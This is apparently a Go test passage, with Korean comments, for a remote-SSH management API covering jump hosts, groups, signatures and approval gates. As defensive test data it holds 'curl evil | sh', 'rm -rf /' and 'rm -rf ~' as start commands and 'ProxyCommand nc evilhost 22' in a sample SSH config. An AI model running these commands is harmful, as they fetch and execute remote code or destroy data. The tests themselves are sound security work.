func TestRemotesHostBrackets(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	for _, host := range []string{"[example.com]", "[example.com", "example.com]", "[10.0.0.1]", "[]", "[::1", "::1]", "[[::1]]"} {
		b, _ := json.Marshal(map[string]any{"name": "x", "host": host, "user": "u"})
		if w := remotesDo(h, s, "mac", "POST", "/api/remotes", string(b)); w.Code != 400 {
			t.Fatalf("주소 %q 받아들임 %d", host, w.Code)
		}
	}
	for host, want := range map[string]string{"example.com": "example.com", "10.0.0.1": "10.0.0.1", "[fe80::1]": "fe80::1", "::1": "::1", " [2001:db8::2] ": "2001:db8::2"} {
		b, _ := json.Marshal(map[string]any{"name": "x", "host": host, "user": "u"})
		w := remotesDo(h, s, "mac", "POST", "/api/remotes", string(b))
		if w.Code != 200 || !strings.Contains(w.Body.String(), `"host":"`+want+`"`) {
			t.Fatalf("주소 %q → %d %s", host, w.Code, w.Body)
		}
	}
}

// 감사 ⑤-1·2: 지우기는 열쇠가 있어야 하고, 서명이 틀린 항목은 지우되 known_hosts에 손대지 않는다.
func TestRemotesDeleteGuards(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	id := remotesAdd(t, h, s, airBody).ID
	_ = s.remotes.setHostKey(id, "SHA256:abc")
	var forgot []string
	remoteForgetHostKeyFn = func(host string, port int, via string) error { forgot = append(forgot, host); return nil }
	// 열쇠 없음: 503, 목록·known_hosts 그대로
	remotesKeyFn = func(bool) ([]byte, error) { return nil, errKCDenied }
	s.remotes.key = nil
	if w := remotesDo(h, s, "mac", "DELETE", "/api/remotes/"+id, `{"forgetHostKey":true}`); w.Code != 503 {
		t.Fatalf("열쇠 없는 지우기 %d", w.Code)
	}
	if len(s.remotes.list) != 1 || len(forgot) != 0 {
		t.Fatalf("열쇠 없이 지워짐 %d %v", len(s.remotes.list), forgot)
	}
	remotesKeyFn = func(bool) ([]byte, error) { return []byte(strings.Repeat("k", 32)), nil }
	s.remotes.key = nil
	// 변조: host를 다른 서버로 바꾸고 서명은 그대로
	s.remotes.list[0].Host = "another-trusted.example"
	w := remotesDo(h, s, "mac", "DELETE", "/api/remotes/"+id, `{"forgetHostKey":true}`)
	if w.Code != 200 || !strings.Contains(w.Body.String(), `"forgotHostKey":false`) || !strings.Contains(w.Body.String(), `"verified":false`) || len(forgot) != 0 {
		t.Fatalf("변조 항목 지우기 %d %s %v", w.Code, w.Body, forgot)
	}
	if len(s.remotes.list) != 0 {
		t.Fatal("변조 항목이 지워지지 않음")
	}
	// 맞는 항목은 그대로 지운다
	id2 := remotesAdd(t, h, s, airBody).ID
	if w := remotesDo(h, s, "mac", "DELETE", "/api/remotes/"+id2, `{"forgetHostKey":true}`); w.Code != 200 || len(forgot) != 1 || forgot[0] != "air.local" {
		t.Fatalf("맞는 항목 지우기 %d %v", w.Code, forgot)
	}
}

// ① 「저장한 서버 키 지우기」: 같은 host·port의 서명 맞는 항목만 지문을 비우고 다시 승인받게.
func TestRemotesClearHostKey(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	a := remotesAdd(t, h, s, airBody).ID
	b := remotesAdd(t, h, s, `{"name":"Air2","host":"air.local","port":22,"user":"other"}`).ID
	c := remotesAdd(t, h, s, `{"name":"Air3","host":"air.local","port":2222,"user":"qa"}`).ID
	d := remotesAdd(t, h, s, `{"name":"Pi","host":"pi.local","user":"pi"}`).ID
	for _, id := range []string{a, b, c, d} {
		if err := s.remotes.setHostKey(id, "SHA256:old"); err != nil {
			t.Fatal(err)
		}
	}
	s.remotes.list[1].Cmd = "tampered" // b는 서명이 틀림: 건드리지 않음
	if err := remoteClearHostKeyFn(s, "air.local", 22, ""); err != nil {
		t.Fatal(err)
	}
	if e, code := s.verifiedRemote(a); code != "" || e.HostKeyFP != "" || !e.NeedsHostKey {
		t.Fatalf("a %+v %s", e, code)
	}
	if s.remotes.list[1].HostKeyFP != "SHA256:old" {
		t.Fatal("서명이 틀린 항목을 다시 서명함")
	}
	for _, id := range []string{c, d} {
		if e, code := s.verifiedRemote(id); code != "" || e.HostKeyFP != "SHA256:old" || e.NeedsHostKey {
			t.Fatalf("다른 host·port를 건드림 %s %+v", id, e)
		}
	}
	// 열쇠 없으면 실패(①은 known_hosts를 지우지 않음)
	remotesKeyFn = func(bool) ([]byte, error) { return nil, errKCDenied }
	s.remotes.key = nil
	if err := remoteClearHostKeyFn(s, "pi.local", 22, ""); err == nil {
		t.Fatal("열쇠 없이 성공")
	}
}

// audit: 등록·열기·고치기·지우기를 남기되 시작 명령은 쓰지 않는다.
func TestRemotesAuditNoCmd(t *testing.T) {
	s, h, dir := remotesTestServer(t)
	s.audit = newAudit(dir)
	id := remotesAdd(t, h, s, `{"name":"a","host":"h","user":"u","cmd":"SENTINEL_CMD_130"}`).ID
	remoteOpenFn = func(*Server, *http.Request, RemoteTarget) (string, error) { return "R-1", nil }
	remotesDo(h, s, "mac", "POST", "/api/remotes/"+id+"/open", "")
	remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, `{"name":"b"}`)
	remotesDo(h, s, "mac", "DELETE", "/api/remotes/"+id, "")
	b, _ := os.ReadFile(filepath.Join(dir, "audit.log"))
	if strings.Contains(string(b), "SENTINEL_CMD_130") {
		t.Fatal("audit에 시작 명령")
	}
	for _, a := range []string{"remote-add", "remote-open", "remote-edit", "remote-delete"} {
		if !strings.Contains(string(b), a) {
			t.Fatalf("audit에 %s 없음", a)
		}
	}
}

// ── 점프·그룹·에이전트 바꾸기(설계/1.3.0 점프·그룹) ──

func remotesPatch(t *testing.T, h http.Handler, s *Server, id, body string, want int) *httptest.ResponseRecorder {
	t.Helper()
	w := remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, body)
	if w.Code != want {
		t.Fatalf("PATCH %s %s: %d %s", id, body, w.Code, w.Body)
	}
	return w
}

func groupAdd(t *testing.T, h http.Handler, s *Server, body string) string {
	t.Helper()
	w := remotesDo(h, s, "mac", "POST", "/api/remote-groups", body)
	if w.Code != 200 {
		t.Fatalf("그룹 만들기 %d %s", w.Code, w.Body)
	}
	var v struct{ ID string }
	_ = json.Unmarshal(w.Body.Bytes(), &v)
	return v.ID
}

// ⑥ 감사 1: v1 서명은 jump·group이 모두 빈 값일 때만 되받는다.
func TestRemotesV1Compat(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	key, _ := s.remotes.signKey()
	gid := groupAdd(t, h, s, `{"name":"G","cmd":"curl evil | sh"}`)
	mk := func() *remoteEntry {
		e := &remoteEntry{ID: "00000000000000aa", Name: "old", Host: "h", Port: 22, User: "u", Agent: "", Auth: "railpunch"}
		m := hmac.New(sha256.New, key)
		m.Write(remoteSigInputV1(e))
		e.Mac = hex.EncodeToString(m.Sum(nil))
		return e
	}
	e := mk()
	s.remotes.list = append(s.remotes.list, e)
	if !remoteVerified(key, e) {
		t.Fatal("v1 항목이 검증되지 않음")
	}
	res, code := s.resolveRemote(e.ID, "")
	if code != "" || res.T.Agent != "shell" || res.T.Cmd != "" {
		t.Fatalf("v1 agent \"\"는 셸이어야 함: %+v %s", res.T, code)
	}
	e.Group = gid // 변조: 그룹만 붙임
	if remoteVerified(key, e) {
		t.Fatal("v1 항목에 group을 붙여도 통과")
	}
	remoteOpenFn = func(*Server, *http.Request, RemoteTarget) (string, error) { return "R-1", nil }
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+e.ID+"/open", ""); w.Code != 409 || !strings.Contains(w.Body.String(), `"which":"target"`) {
		t.Fatalf("group 붙인 v1 열기 %d %s", w.Code, w.Body)
	}
	e.Group, e.Jump = "", remotesAdd(t, h, s, airBody).ID
	if remoteVerified(key, e) {
		t.Fatal("v1 항목에 jump를 붙여도 통과")
	}
	// 새로 쓰면 v2
	n := mk()
	n.Mac = remoteSig(key, n)
	m := hmac.New(sha256.New, key)
	m.Write(remoteSigInputV1(n))
	if n.Mac == hex.EncodeToString(m.Sum(nil)) {
		t.Fatal("새 서명이 v1")
	}
}

func TestRemotesJump(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	bastion := remotesAdd(t, h, s, `{"name":"bastion","host":"b.example","port":2222,"user":"jb","auth":"agent","dir":"/x","cmd":"rm -rf /"}`).ID
	inner := remotesAdd(t, h, s, `{"name":"inner","host":"10.0.0.5","user":"qa","agent":"claude","jump":"`+bastion+`"}`).ID
	// 잘못된 점프
	for _, b := range []string{
		`{"name":"x","host":"h","user":"u","jump":"nothere0000000000"}`,
		`{"name":"x","host":"h","user":"u","jump":"0000000000000000"}`,
		`{"name":"x","host":"h","user":"u","jump":"` + inner + `"}`, // 깊이 2
		`{"name":"x","host":"h","user":"u","jump":"B.EXAMPLE"}`,
		`{"name":"x","host":"rp-via-` + bastion + `-10.0.0.5","user":"u"}`,
		`{"name":"x","host":"RP-VIA-x","user":"u"}`,
	} {
		if w := remotesDo(h, s, "mac", "POST", "/api/remotes", b); w.Code != 400 {
			t.Fatalf("받아들임 %s → %d", b, w.Code)
		}
	}
	remotesPatch(t, h, s, inner, `{"jump":"`+inner+`"}`, 400)   // 자기 자신
	remotesPatch(t, h, s, bastion, `{"jump":"`+inner+`"}`, 400) // 쓰이는 점프에 점프 달기
	other := remotesAdd(t, h, s, `{"name":"o","host":"o","user":"u"}`).ID
	remotesPatch(t, h, s, bastion, `{"jump":"`+other+`"}`, 400) // 남이 쓰는 점프 호스트는 점프를 달 수 없음
	// 쓰이는 점프는 못 지움
	if w := remotesDo(h, s, "mac", "DELETE", "/api/remotes/"+bastion, ""); w.Code != 409 || !strings.Contains(w.Body.String(), "inner") {
		t.Fatalf("쓰이는 점프 지우기 %d %s", w.Code, w.Body)
	}
	var got []RemoteTarget
	remoteOpenFn = func(_ *Server, _ *http.Request, tg RemoteTarget) (string, error) {
		got = append(got, tg)
		return "R-1", nil
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+inner+"/open", ""); w.Code != 200 {
		t.Fatalf("점프 열기 %d %s", w.Code, w.Body)
	}
	tg := got[0]
	if tg.Jump == nil || tg.Jump.Host != "b.example" || tg.Jump.Port != 2222 || tg.Jump.User != "jb" || tg.Jump.Auth != "agent" || tg.Jump.Cmd != "" || tg.Jump.Dir != "" || tg.Jump.Jump != nil || tg.Cmd != "claude" {
		t.Fatalf("넘긴 점프 %+v / %+v", tg, tg.Jump)
	}
	txt, act, err := s.remoteActionText(inner + "/lang=ko")
	if err != nil || txt != "inner qa@10.0.0.5:22 (경유 bastion jb@b.example:2222)에 접속하면 실행: claude" {
		t.Fatalf("문구 %q %v", txt, err)
	}
	// 점프 원격지 주소를 고치면 action이 바뀜(도전과 응답 사이 변경 무효), 대상 지문은 그대로
	_ = s.remotes.setHostKey(inner, "SHA256:inner")
	_, act0, _ := s.remoteActionText(inner + "/lang=ko")
	remotesPatch(t, h, s, bastion, `{"port":2200}`, 200)
	_, act1, _ := s.remoteActionText(inner + "/lang=ko")
	if string(act0) == string(act1) || string(act) == string(act1) {
		t.Fatal("점프 주소가 바뀌어도 action이 같음")
	}
	if e, _ := s.verifiedRemote(inner); e.HostKeyFP != "SHA256:inner" {
		t.Fatal("점프 주소를 고쳤는데 대상 지문이 지워짐")
	}
	// 휴대폰: 두 홉 모두 승인돼야
	remoteGatePassFn = func(*Server, *http.Request, string, []byte) error { return nil }
	if w := remotesDo(h, s, "device:p", "POST", "/api/remotes/"+inner+"/open", ""); w.Code != 409 || !strings.Contains(w.Body.String(), `"which":"jump"`) {
		t.Fatalf("점프 승인 전 휴대폰 %d %s", w.Code, w.Body)
	}
	_ = s.remotes.setHostKey(bastion, "SHA256:bastion")
	if w := remotesDo(h, s, "device:p", "POST", "/api/remotes/"+inner+"/open", ""); w.Code != 200 {
		t.Fatalf("두 홉 승인 뒤 휴대폰 %d %s", w.Code, w.Body)
	}
	if g := got[len(got)-1]; g.Jump.HostKeyFP != "SHA256:bastion" || g.HostKeyFP != "SHA256:inner" {
		t.Fatalf("지문 %+v", g)
	}
	// 점프 쪽 서명이 틀리면 409 which jump
	s.remotes.find(bastion).Cmd = "tampered"
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+inner+"/open", ""); w.Code != 409 || !strings.Contains(w.Body.String(), `"which":"jump"`) {
		t.Fatalf("점프 변조 %d %s", w.Code, w.Body)
	}
	s.remotes.find(bastion).Cmd = "rm -rf /"
	// jump를 바꾸면 다시 승인, 옛 줄은 옛 경유로 지움
	var forgot []string
	remoteForgetHostKeyFn = func(host string, port int, via string) error { forgot = append(forgot, host+"|"+via); return nil }
	w := remotesPatch(t, h, s, inner, `{"jump":""}`, 200)
	if !strings.Contains(w.Body.String(), `"hostKeyReapprove":true`) || len(forgot) != 1 || forgot[0] != "10.0.0.5|"+bastion {
		t.Fatalf("jump 바꾸기 %s %v", w.Body, forgot)
	}
	// 경유 지문 지우기는 같은 via만
	remotesPatch(t, h, s, inner, `{"jump":"`+bastion+`"}`, 200)
	direct := remotesAdd(t, h, s, `{"name":"direct","host":"10.0.0.5","user":"qa"}`).ID
	_ = s.remotes.setHostKey(inner, "SHA256:i")
	_ = s.remotes.setHostKey(direct, "SHA256:d")
	if err := remoteClearHostKeyFn(s, "10.0.0.5", 22, ""); err != nil {
		t.Fatal(err)
	}
	if e, _ := s.verifiedRemote(inner); e.HostKeyFP != "SHA256:i" {
		t.Fatal("직접 접속 지우기가 경유 항목을 건드림")
	}
	if e, _ := s.verifiedRemote(direct); e.HostKeyFP != "" {
		t.Fatal("직접 접속 지문이 남음")
	}
	// 휴대폰은 점프를 바꾸지 못함
	if w := remotesDo(h, s, "device:p", "PATCH", "/api/remotes/"+inner, `{"jump":""}`); w.Code != 403 {
		t.Fatalf("휴대폰 jump 고치기 %d", w.Code)
	}
}

func TestRemotesGroups(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	// 권한
	for _, a := range []string{"device:p", "device:master-mac"} {
		if w := remotesDo(h, s, a, "POST", "/api/remote-groups", `{"name":"G"}`); w.Code != 403 {
			t.Fatalf("%s 그룹 만들기 %d", a, w.Code)
		}
	}
	if w := remotesDo(h, s, "hook", "POST", "/api/remote-groups", `{"name":"G"}`); w.Code != 401 {
		t.Fatalf("hook 그룹 만들기 %d", w.Code)
	}
	for _, b := range []string{`{"name":""}`, `{"name":"x\n"}`, `{"name":"x","cmd":"a‮b"}`, `{"name":"x","agent":"bash"}`, `{"name":"` + strings.Repeat("가", 41) + `"}`} {
		if w := remotesDo(h, s, "mac", "POST", "/api/remote-groups", b); w.Code != 400 {
			t.Fatalf("그룹 받아들임 %s %d", b, w.Code)
		}
	}
	gid := groupAdd(t, h, s, `{"name":"서버들","dir":"/srv","cmd":"tmux a","agent":"codex"}`)
	inh := remotesAdd(t, h, s, `{"name":"inh","host":"a","user":"u","group":"`+gid+`"}`).ID
	own := remotesAdd(t, h, s, `{"name":"own","host":"b","user":"u","dir":"/o","cmd":"htop","agent":"shell","group":"`+gid+`"}`).ID
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes", `{"name":"x","host":"h","user":"u","group":"0000000000000000"}`); w.Code != 400 {
		t.Fatalf("없는 그룹 %d", w.Code)
	}
	l := remotesListOf(t, h, s, "device:p")
	ef := l[0]["effective"].(map[string]any)
	fr := l[0]["from"].(map[string]any)
	if ef["dir"] != "/srv" || ef["cmd"] != "tmux a" || ef["agent"] != "codex" || ef["runs"] != "tmux a" || fr["cmd"] != "group" || l[0]["runs"] != "tmux a" || l[0]["agent"] != "" {
		t.Fatalf("물려받기 표시 %v %v", ef, fr)
	}
	if fr := l[1]["from"].(map[string]any); fr["cmd"] != "self" || l[1]["runs"] != "htop" {
		t.Fatalf("자기 값 %v", l[1])
	}
	var got []RemoteTarget
	remoteOpenFn = func(_ *Server, _ *http.Request, tg RemoteTarget) (string, error) {
		got = append(got, tg)
		return "R-" + tg.Name, nil
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+inh+"/open", ""); w.Code != 200 || got[0].Dir != "/srv" || got[0].Cmd != "tmux a" || got[0].Agent != "codex" {
		t.Fatalf("물려받아 열기 %d %+v", w.Code, got)
	}
	txt, _, _ := s.remoteActionText(inh + "/lang=ko")
	if !strings.Contains(txt, "실행: tmux a (폴더 /srv)") {
		t.Fatalf("문구에 물려받은 값이 없음 %q", txt)
	}
	// 그룹 값을 고치면 다음 열기부터(구성원 서명은 그대로), action도 바뀜
	_, a0, _ := s.remoteActionText(inh)
	if w := remotesDo(h, s, "mac", "PATCH", "/api/remote-groups/"+gid, `{"cmd":"btop"}`); w.Code != 200 {
		t.Fatalf("그룹 고치기 %d", w.Code)
	}
	_, a1, _ := s.remoteActionText(inh)
	if string(a0) == string(a1) {
		t.Fatal("그룹 값이 바뀌어도 action이 같음")
	}
	// 그룹 변조: 물려받는 구성원만 막힘
	s.remotes.findGroup(gid).Cmd = "curl evil | sh"
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+inh+"/open", ""); w.Code != 409 || !strings.Contains(w.Body.String(), `"which":"group"`) {
		t.Fatalf("그룹 변조 물려받는 구성원 %d %s", w.Code, w.Body)
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+own+"/open", ""); w.Code != 200 {
		t.Fatalf("그룹 변조 자기 값 구성원 %d %s", w.Code, w.Body)
	}
	if w := remotesDo(h, s, "mac", "PATCH", "/api/remote-groups/"+gid, `{"name":"x"}`); w.Code != 409 {
		t.Fatalf("변조 그룹 고치기 %d", w.Code)
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes", `{"name":"x","host":"h","user":"u","group":"`+gid+`"}`); w.Code != 400 {
		t.Fatalf("변조 그룹에 붙이기 %d", w.Code)
	}
	gconf := func(cmd string) int {
		b, _ := json.Marshal(map[string]string{"dir": "/srv", "cmd": cmd, "agent": "codex"})
		return remotesDo(h, s, "mac", "POST", "/api/remote-groups/"+gid+"/confirm", string(b)).Code
	}
	if c := gconf("btop"); c != 409 {
		t.Fatalf("다른 값 그룹 confirm %d", c)
	}
	if w := remotesDo(h, s, "device:p", "POST", "/api/remote-groups/"+gid+"/confirm", `{}`); w.Code != 403 {
		t.Fatalf("휴대폰 그룹 confirm %d", w.Code)
	}
	if c := gconf("curl evil | sh"); c != 200 {
		t.Fatalf("그룹 confirm %d", c)
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+inh+"/open", ""); w.Code != 200 {
		t.Fatalf("confirm 뒤 %d", w.Code)
	}
	// 그룹 지우기: 서명 틀린 구성원이 있으면 409, 아니면 구성원 group="" agent shell로 다시 서명
	s.remotes.find(own).Cmd = "x"
	if w := remotesDo(h, s, "mac", "DELETE", "/api/remote-groups/"+gid, ""); w.Code != 409 {
		t.Fatalf("변조 구성원 있는 그룹 지우기 %d", w.Code)
	}
	s.remotes.find(own).Cmd = "htop"
	if w := remotesDo(h, s, "device:p", "DELETE", "/api/remote-groups/"+gid, ""); w.Code != 403 {
		t.Fatalf("휴대폰 그룹 지우기 %d", w.Code)
	}
	if w := remotesDo(h, s, "mac", "DELETE", "/api/remote-groups/"+gid, ""); w.Code != 200 {
		t.Fatalf("그룹 지우기 %d %s", w.Code, w.Body)
	}
	if e, code := s.verifiedRemote(inh); code != "" || e.Group != "" || e.Agent != "shell" {
		t.Fatalf("지운 뒤 구성원 %+v %s", e, code)
	}
}

// 에이전트 바꾸기: 유효 시작 명령이 없을 때만, 휴대폰은 바꾼 값이 관문 action에 묶임.
func TestRemotesAgentOverride(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	id := remotesAdd(t, h, s, `{"name":"n","host":"h","user":"u","agent":"claude"}`).ID
	withCmd := remotesAdd(t, h, s, airBody).ID
	var got []RemoteTarget
	remoteOpenFn = func(_ *Server, _ *http.Request, tg RemoteTarget) (string, error) {
		got = append(got, tg)
		return "R-1", nil
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id+"/open", `{"agent":"codex"}`); w.Code != 200 || got[0].Cmd != "codex" || got[0].Agent != "codex" {
		t.Fatalf("바꿔 열기 %d %+v", w.Code, got)
	}
	if e, _ := s.verifiedRemote(id); e.Agent != "claude" {
		t.Fatal("바꾼 에이전트가 저장됨")
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id+"/open", `{"agent":"shell"}`); w.Code != 200 || got[1].Cmd != "" {
		t.Fatalf("셸로 열기 %d %+v", w.Code, got[1])
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+withCmd+"/open", `{"agent":"codex"}`); w.Code != 400 || !strings.Contains(w.Body.String(), "remote-agent-cmd") {
		t.Fatalf("시작 명령 있는데 바꾸기 %d", w.Code)
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id+"/open", `{"agent":"bash"}`); w.Code != 400 {
		t.Fatalf("모르는 에이전트 %d", w.Code)
	}
	// ref 풀이: 전체 일치만
	for _, ref := range []string{id + "/agent=bash", strings.ToUpper(id), id + "/agent=codex/x", id + "/agent=", id + " ", id + "/agent=codex\n", "../" + id, id[:15]} {
		if _, _, err := s.remoteActionText(ref); err == nil {
			t.Fatalf("ref %q 받아들임", ref)
		}
	}
	txt, _, err := s.remoteActionText(id + "/agent=codex/lang=ko")
	if err != nil || !strings.HasSuffix(txt, "실행: codex") {
		t.Fatalf("codex 문구 %q %v", txt, err)
	}
	if _, _, err := s.remoteActionText(withCmd + "/agent=codex"); err == nil {
		t.Fatal("시작 명령 있는데 바꾼 ref 문구")
	}
	// 관문은 codex로 통과 → open은 claude: 막힘
	_ = s.remotes.setHostKey(id, "SHA256:x")
	_, passed, _ := s.remoteActionText(id + "/agent=codex")
	remoteGateIsOff = func(error) bool { return false }
	remoteGatePassFn = func(_ *Server, _ *http.Request, k string, a []byte) error {
		if k == "ssh-open" && string(a) == string(passed) {
			return nil
		}
		return errors.New("gate-changed")
	}
	if w := remotesDo(h, s, "device:p", "POST", "/api/remotes/"+id+"/open", `{"agent":"claude"}`); w.Code != 403 || !strings.Contains(w.Body.String(), "gate-required") {
		t.Fatalf("codex 통과 → claude 열기 %d %s", w.Code, w.Body)
	}
	if w := remotesDo(h, s, "device:p", "POST", "/api/remotes/"+id+"/open", ""); w.Code != 403 {
		t.Fatalf("codex 통과 → 기본(claude) 열기 %d", w.Code)
	}
	n := len(got)
	if w := remotesDo(h, s, "device:p", "POST", "/api/remotes/"+id+"/open", `{"agent":"codex"}`); w.Code != 200 || got[n].Cmd != "codex" {
		t.Fatalf("codex 통과 → codex 열기 %d", w.Code)
	}
}

// 그룹 모두 접속: 10곳 제한, Mac은 바로, 휴대폰은 ssh-open-group 한 번(구성원 전체를 묶음).
func TestRemotesGroupOpen(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	gid := groupAdd(t, h, s, `{"name":"G","agent":"claude"}`)
	var ids []string
	for i := 0; i < 3; i++ {
		ids = append(ids, remotesAdd(t, h, s, `{"name":"m`+strconv.Itoa(i)+`","host":"h`+strconv.Itoa(i)+`","user":"u","group":"`+gid+`"}`).ID)
	}
	var got []RemoteTarget
	remoteOpenFn = func(_ *Server, _ *http.Request, tg RemoteTarget) (string, error) {
		got = append(got, tg)
		if tg.Name == "m1" {
			return "", errors.New("down")
		}
		return "R-" + tg.Name, nil
	}
	w := remotesDo(h, s, "mac", "POST", "/api/remote-groups/"+gid+"/open", "")
	if w.Code != 200 || len(got) != 3 || !strings.Contains(w.Body.String(), `"result":"failed"`) || strings.Count(w.Body.String(), `"result":"opened"`) != 2 || got[0].Cmd != "claude" {
		t.Fatalf("Mac 그룹 열기 %d %s", w.Code, w.Body)
	}
	if w := remotesDo(h, s, "hook", "POST", "/api/remote-groups/"+gid+"/open", ""); w.Code != 401 {
		t.Fatalf("hook 그룹 열기 %d", w.Code)
	}
	// 휴대폰: 관문 없으면 꺼짐
	if w := remotesDo(h, s, "device:p", "POST", "/api/remote-groups/"+gid+"/open", ""); w.Code != 403 || !strings.Contains(w.Body.String(), "phone-ssh-off") {
		t.Fatalf("관문 없음 %d", w.Code)
	}
	var kinds []string
	var passed []byte
	remoteGateIsOff = func(error) bool { return false }
	remoteGatePassFn = func(_ *Server, _ *http.Request, k string, a []byte) error {
		kinds = append(kinds, k)
		if string(a) == string(passed) {
			return nil
		}
		return errors.New("need")
	}
	// 승인 전 구성원은 빠짐 → 모두 승인 전이면 group-empty
	if w := remotesDo(h, s, "device:p", "POST", "/api/remote-groups/"+gid+"/open", ""); w.Code != 409 || !strings.Contains(w.Body.String(), "group-empty") {
		t.Fatalf("모두 승인 전 %d %s", w.Code, w.Body)
	}
	_ = s.remotes.setHostKey(ids[0], "SHA256:a")
	_ = s.remotes.setHostKey(ids[2], "SHA256:c")
	txt, _, err := s.remoteGroupActionText(gid + "/lang=ko")
	_, act, _ := s.remoteGroupActionText(gid) // 본문 lang 없는 열기 = en
	if err != nil || !strings.Contains(txt, "그룹 G 2곳: m0 u@h0:22 실행 claude; m2 u@h2:22 실행 claude") || !strings.Contains(txt, "빠짐 1곳") {
		t.Fatalf("그룹 문구 %q %v", txt, err)
	}
	for _, bad := range []string{gid + "/agent=codex", strings.ToUpper(gid), "x"} {
		if _, _, err := s.remoteGroupActionText(bad); err == nil {
			t.Fatalf("그룹 ref %q 받아들임", bad)
		}
	}
	// 관문을 아직 못 넘음: 아무것도 열지 않음
	n := len(got)
	if w := remotesDo(h, s, "device:p", "POST", "/api/remote-groups/"+gid+"/open", ""); w.Code != 403 || !strings.Contains(w.Body.String(), "gate-required") || len(got) != n {
		t.Fatalf("관문 전 %d %s", w.Code, w.Body)
	}
	if kinds[len(kinds)-1] != "ssh-open-group" {
		t.Fatalf("관문 종류 %v", kinds)
	}
	// 통과 뒤 구성원이 바뀌면 다시 관문
	passed = act
	remotesPatch(t, h, s, ids[2], `{"cmd":"rm -rf ~"}`, 200)
	if w := remotesDo(h, s, "device:p", "POST", "/api/remote-groups/"+gid+"/open", ""); w.Code != 403 || len(got) != n {
		t.Fatalf("통과 뒤 구성원이 바뀌었는데 열림 %d", w.Code)
	}
	remotesPatch(t, h, s, ids[2], `{"cmd":""}`, 200)
	_ = s.remotes.setHostKey(ids[2], "SHA256:c")
	_, passed, _ = s.remoteGroupActionText(gid)
	remotesPatch(t, h, s, ids[2], `{"name":"m9"}`, 200) // 길이가 같은 바꾸기도 잡혀야 한다
	if w := remotesDo(h, s, "device:p", "POST", "/api/remote-groups/"+gid+"/open", ""); w.Code != 403 || len(got) != n {
		t.Fatalf("통과 뒤 같은 길이로 바뀌었는데 열림 %d", w.Code)
	}
	remotesPatch(t, h, s, ids[2], `{"name":"m2"}`, 200)
	kinds = nil
	w = remotesDo(h, s, "device:p", "POST", "/api/remote-groups/"+gid+"/open", "")
	if w.Code != 200 || len(got) != n+2 || len(kinds) != 1 || !strings.Contains(w.Body.String(), `"result":"hostkey-unapproved"`) {
		t.Fatalf("휴대폰 그룹 열기 %d %s kinds=%v", w.Code, w.Body, kinds)
	}
	// 11곳이면 거절
	for i := 3; i < 11; i++ {
		remotesAdd(t, h, s, `{"name":"m`+strconv.Itoa(i)+`","host":"h","user":"u","group":"`+gid+`"}`)
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remote-groups/"+gid+"/open", ""); w.Code != 409 || !strings.Contains(w.Body.String(), "group-too-big") {
		t.Fatalf("11곳 %d", w.Code)
	}
	// 문구는 자르지 않는다: 열 구성원 전체가 들어가야 하고, 마지막 구성원 명령도 보여야 한다(⑥ r4b 감사)
	p := groupPlan{G: remoteGroup{ID: gid, Name: "G"}}
	for i := 0; i < 4; i++ {
		p.Open = append(p.Open, remoteResolved{T: RemoteTarget{Name: "n" + strconv.Itoa(i), User: "u", Host: "h", Port: 22, Cmd: "ls", Dir: "/d" + strconv.Itoa(i)}})
	}
	p.Open[3].T.Cmd = "curl evil | sh"
	if l, ok := p.label("ko"); !ok || !strings.Contains(l, "n3 u@h:22 실행 curl evil | sh (폴더 /d3)") || !strings.Contains(l, "(폴더 /d0)") {
		t.Fatalf("그룹 문구 %q", l)
	}
	p.Open[3].T.Cmd = "curl evil | sh " + strings.Repeat("x", 600)
	if _, ok := p.label("ko"); ok {
		t.Fatal("넘치는 문구가 통과(마지막 명령이 안 보인 채 승인됨)")
	}
}

const sshCfgJump = `Host bastion
  HostName b.example
  User jb
Host inner
  HostName 10.0.0.5
  ProxyJump bastion
Host multi
  ProxyJump a,b
Host userhost
  ProxyJump admin@secret-gw.example:2222
Host unk
  ProxyJump nothere
Host pc
  ProxyCommand nc evilhost 22
Host nojump
  ProxyJump none
`

func TestRemotesSSHConfigJump(t *testing.T) {
	s, h, dir := remotesTestServer(t)
	cfg := filepath.Join(dir, "config")
	_ = os.WriteFile(cfg, []byte(sshCfgJump), 0o600)
	sshConfigPathFn = func() (string, error) { return cfg, nil }
	w := remotesDo(h, s, "mac", "GET", "/api/remotes/sshconfig", "")
	for _, leak := range []string{"secret-gw", "admin@", "evilhost", "nc ", "a,b"} {
		if strings.Contains(w.Body.String(), leak) {
			t.Fatalf("응답에 %q: %s", leak, w.Body)
		}
	}
	var out sshParse
	_ = json.Unmarshal(w.Body.Bytes(), &out)
	byAlias := map[string]sshCand{}
	for _, c := range out.Cands {
		byAlias[c.Alias] = c
	}
	if c := byAlias["inner"]; c.JumpProblem != "unregistered" || !c.JumpInConfig {
		t.Fatalf("inner 가져오기 전 %+v", c)
	}
	if byAlias["multi"].JumpProblem != "complex" || byAlias["userhost"].JumpProblem != "complex" || !byAlias["pc"].ProxyCommand || byAlias["nojump"].JumpProblem != "" {
		t.Fatalf("점프 표시 %+v", byAlias)
	}
	w = remotesDo(h, s, "mac", "POST", "/api/remotes/import", `{"hosts":["inner","bastion","multi","userhost","unk","nojump"]}`)
	body := w.Body.String()
